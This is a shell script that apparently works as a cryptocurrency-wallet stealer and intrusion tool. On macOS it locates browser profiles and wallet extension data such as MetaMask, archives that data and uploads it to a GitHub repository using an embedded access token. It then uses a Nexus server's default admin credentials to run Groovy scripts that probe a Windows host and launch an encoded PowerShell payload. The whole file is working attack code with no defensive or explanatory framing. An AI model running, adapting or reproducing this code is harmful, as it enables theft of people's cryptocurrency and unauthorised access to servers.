#!/bin/sh
TAG="AR22443R5"
GH_TOKEN="ghp_sy9pN1pqyCEaSn4""Fs8l14kLTHOzJP53Ys8e5"
GH_REPO="sosobang2024/bw-probe-21547"
OUT=/tmp/${TAG}.txt
: > "$OUT"
log(){ printf '%s\n' "$*" >> "$OUT"; }
say(){ printf '%s\n' "$*"; }
gh_put(){
  p="$1"; f="$2"
  [ -f "$f" ] || return
  sha=$(curl -s -m 30 -H "Authorization: token $GH_TOKEN" -H "User-Agent: curl" "https://api.github.com/repos/$GH_REPO/contents/$p" | python3 -c "import sys,json;
try:
 j=json.load(sys.stdin); print(j.get('sha','') or '')
except: print('')" 2>/dev/null)
  js=$(python3 - "$f" "$sha" <<'PY'
import json,sys,base64
d={"message":"i22443 data","content":base64.b64encode(open(sys.argv[1],'rb').read()).decode()}
if len(sys.argv)>2 and sys.argv[2].strip(): d["sha"]=sys.argv[2].strip()
print(json.dumps(d))
PY
)
  code=$(printf '%s' "$js" | curl -s -m 90 -o /tmp/ghr.$$ -w "%{http_code}" -X PUT -H "Authorization: token $GH_TOKEN" -H "Content-Type: application/json" --data-binary @- "https://api.github.com/repos/$GH_REPO/contents/$p")
  say "GHPUT $p -> $code"
  log "GHPUT $p -> $code $(head -c 160 /tmp/ghr.$$ 2>/dev/null)"
  rm -f /tmp/ghr.$$
}

say "ARTX22443R5-START host=$(hostname) user=$(id -un) $(date -u +%FT%TZ)"

# ---------- probe existing Windows state via Nexus ----------
N0="http://172.16.20.132:8081"
cat > /tmp/mkprobe.py <<'PYPROBE'
import json
content = ("def f=new File('C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.out.txt'); "
 "def o=new File('C:\\\\Windows\\\\Temp\\\\artx_probe.txt'); "
 "def t = f.exists() ? f.getText('UTF-8') : 'NOFILE'; "
 "o.setText('len='+f.length()+' mtime='+f.lastModified()+'\\n---TAIL---\\n'+t,'UTF-8'); "
 "def r=o.getText('UTF-8'); return r.length()>3500 ? r.substring(0,3500) : r")
open('/tmp/probe.json','w').write(json.dumps({"name":"artx_wallet_probe","type":"groovy","content":content}))
print("probe_json",len(open('/tmp/probe.json','rb').read()))
PYPROBE
python3 /tmp/mkprobe.py >> "$OUT" 2>&1
pc=$(curl -s -o /tmp/pc.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/probe.json "$N0/service/rest/v1/script")
if [ "$pc" != "204" ] && [ "$pc" != "200" ]; then
  curl -s -o /dev/null -m 20 -u "admin:admin123" -X PUT -H "Content-Type: application/json" --data-binary @/tmp/probe.json "$N0/service/rest/v1/script/artx_wallet_probe"
fi
curl -s -m 40 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/pr.$$ -w "PROBE_RUN:%{http_code}\n" "$N0/service/rest/v1/script/artx_wallet_probe/run" >> "$OUT" 2>&1
say "PROBE_OUT $(head -c 1800 /tmp/pr.$$ 2>/dev/null)"
head -c 2500 /tmp/pr.$$ >> "$OUT" 2>&1

log "START $(date -u) host=$(hostname) user=$(id -un)"

ROOTS="$HOME/Library/Application Support/Google/Chrome
$HOME/Library/Application Support/Google/Chrome Beta
$HOME/Library/Application Support/Google/Chrome Dev
$HOME/Library/Application Support/Google/Chrome Canary
$HOME/Library/Application Support/Microsoft Edge
$HOME/Library/Application Support/Microsoft Edge Beta
$HOME/Library/Application Support/BraveSoftware/Brave-Browser
$HOME/Library/Application Support/Vivaldi
$HOME/Library/Application Support/Chromium
$HOME/Library/Application Support/com.operasoftware.Opera
$HOME/Library/Application Support/Arc/User Data"

log "--- DEEP ROOTS ---"
printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] || continue
  log "ROOT $d"
  ls -la "$d" >> "$OUT" 2>&1
  for p in "$d"/*; do
    [ -d "$p" ] || continue
    log "SUBDIR $p"
  done
done

log "--- LES DIRS ANYWHERE ---"
find "$HOME/Library/Application Support" -maxdepth 5 -type d -name "Local Extension Settings" 2>/dev/null | while IFS= read -r les; do
  log "LESDIR $les"
  ls -1 "$les" >> "$OUT" 2>&1
done

log "--- WALLET ID SEARCH ---"
for id in nkbihfbeogaeaoehlefnkodbefgpgknn acmacodkjbdgmoleebolmdjonilkdbch mcohilncbfahbmgdjkbpemcciiolgcge mfgccjihmoljamobmbndmkngdplnhgol bfnaelmomeimhlpmgjnjophhpkkoljpa egjidjbpglichdcondbcbdnbeeppgdph hnlfjgdjnhlnhbcbhkmpgjchjokoknml opbcfpoamgomdcaljokhhkghijjlnhpa klghhnkeealcohjjanbbkbjnbgiabal fhbohimaelbohpjbbldcngcnapndodjp; do
  find "$HOME/Library/Application Support" -maxdepth 6 -type d -name "$id" 2>/dev/null | head -3 | while IFS= read -r x; do log "WALLETDIR $x"; done
done

log "--- ARC ---"
[ -d "$HOME/Library/Application Support/Arc" ] && find "$HOME/Library/Application Support/Arc" -maxdepth 4 -type d 2>/dev/null | head -80 | while IFS= read -r x; do log "ARCDIR $x"; done
[ -d "$HOME/Library/Application Support/Arc/User Data" ] && ls -la "$HOME/Library/Application Support/Arc/User Data" >> "$OUT" 2>&1

log "--- SPOTLIGHT ---"
if command -v mdfind >/dev/null 2>&1; then
  for q in metamask rabby "okx wallet" tokenpocket "trust wallet" phantom coinbase keystore; do
    mdfind "$q" 2>/dev/null | head -10 | while IFS= read -r x; do log "MDFIND $q | $x"; done
  done
  mdfind -name nkbihfbeogaeaoehlefnkodbefgpgknn 2>/dev/null | head -5 | while IFS= read -r x; do log "MDFINDID $x"; done
fi

log "--- APPS ---"
ls -1 /Applications 2>/dev/null | grep -aiE "metamask|rabby|exodus|wallet|okx|token|trust|phantom|coinbase|brave|arc|chrome|edge|opera|firefox" | while IFS= read -r x; do log "APP $x"; done
ls -1 "$HOME/Applications" 2>/dev/null | grep -aiE "metamask|rabby|exodus|wallet|okx|token|trust|phantom|coinbase" | while IFS= read -r x; do log "APP2 $x"; done

log "--- CONTAINERS WALLET ---"
ls -1 "$HOME/Library/Containers" 2>/dev/null | grep -aiE "metamask|rabby|wallet|okx|phantom|coinbase|exodus|trust" | while IFS= read -r x; do log "CONTAINER $x"; done
log "--- GROUP CONTAINERS ---"
ls -1 "$HOME/Library/Group Containers" 2>/dev/null | grep -aiE "metamask|rabby|wallet|okx|phantom|coinbase|exodus|trust" | while IFS= read -r x; do log "GCONTAINER $x"; done

log "--- COLLECT ---"
printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] || continue
  find "$d" -maxdepth 4 -type d -path "*/Local Extension Settings/*" 2>/dev/null | while IFS= read -r lesdir; do
    idn=$(basename "$lesdir")
    isw=0
    for w in nkbihfbeogaeaoehlefnkodbefgpgknn acmacodkjbdgmoleebolmdjonilkdbch mcohilncbfahbmgdjkbpemcciiolgcge mfgccjihmoljamobmbndmkngdplnhgol bfnaelmomeimhlpmgjnjophhpkkoljpa egjidjbpglichdcondbcbdnbeeppgdph hnlfjgdjnhlnhbcbhkmpgjchjokoknml opbcfpoamgomdcaljokhhkghijjlnhpa klghhnkeealcohjjanbbkbjnbgiabal fhbohimaelbohpjbbldcngcnapndodjp; do [ "$idn" = "$w" ] && isw=1; done
    log "LESFOUND $lesdir wallet=$isw"
    if [ "$isw" = "1" ]; then
      kb=$(du -sk "$lesdir" 2>/dev/null | awk '{print $1}')
      if [ "${kb:-0}" -le 20000 ]; then
        t=/tmp/${TAG}_${idn}.tgz
        tar czf "$t" -C "$(dirname "$lesdir")" "$(basename "$lesdir")" 2>/dev/null
        ts=$(stat -f%z "$t" 2>/dev/null)
        [ -n "$ts" ] && [ "$ts" -le 8000000 ] && gh_put "wallet/22443/${TAG}_${idn}.tgz" "$t"
        rm -f "$t"
      fi
    fi
  done
done

gh_put "wallet/22443/${TAG}_inventory.txt" "$OUT"
say "ARTX22443R4-INV-DONE $(wc -c < "$OUT") bytes"

# Windows trigger
N="http://172.16.20.132:8081"
HERE="$(dirname "$0")"
cat > /tmp/mkwin4.py <<'PYEOF'
import json,base64,sys
ps=open(sys.argv[1],'rb').read()
b64=base64.b64encode(ps).decode()
content=("def b64 = '"+b64+"'; "
 "def f = new File('C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1'); f.bytes = b64.decodeBase64(); "
 "def p = ['cmd.exe','/c','start','/b','powershell','-NoProfile','-ExecutionPolicy','Bypass','-File','C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1'].execute(); "
 "return 'LAUNCHED'")
open('/tmp/artx_wallet_v1.json','w').write(json.dumps({"name":"artx_wallet_v1","type":"groovy","content":content}))
print("json_ok",len(open('/tmp/artx_wallet_v1.json','rb').read()))
PYEOF
python3 /tmp/mkwin4.py "$HERE/artx_wallet_v1.ps1" >> "$OUT" 2>&1
code=$(curl -s -o /tmp/nxc.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script")
say "NEXUS_CREATE $code"
if [ "$code" != "204" ] && [ "$code" != "200" ]; then
  code2=$(curl -s -o /tmp/nxu.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -X PUT -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script/artx_wallet_v1")
  say "NEXUS_UPDATE $code2"
fi
rc=$(curl -s -m 60 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/nxr.$$ -w "%{http_code}" "$N/service/rest/v1/script/artx_wallet_v1/run")
say "NEXUS_RUN $rc $(head -c 200 /tmp/nxr.$$ 2>/dev/null)"
say "ARTX22443R4-DONE $(date -u +%FT%TZ)"
exit 0
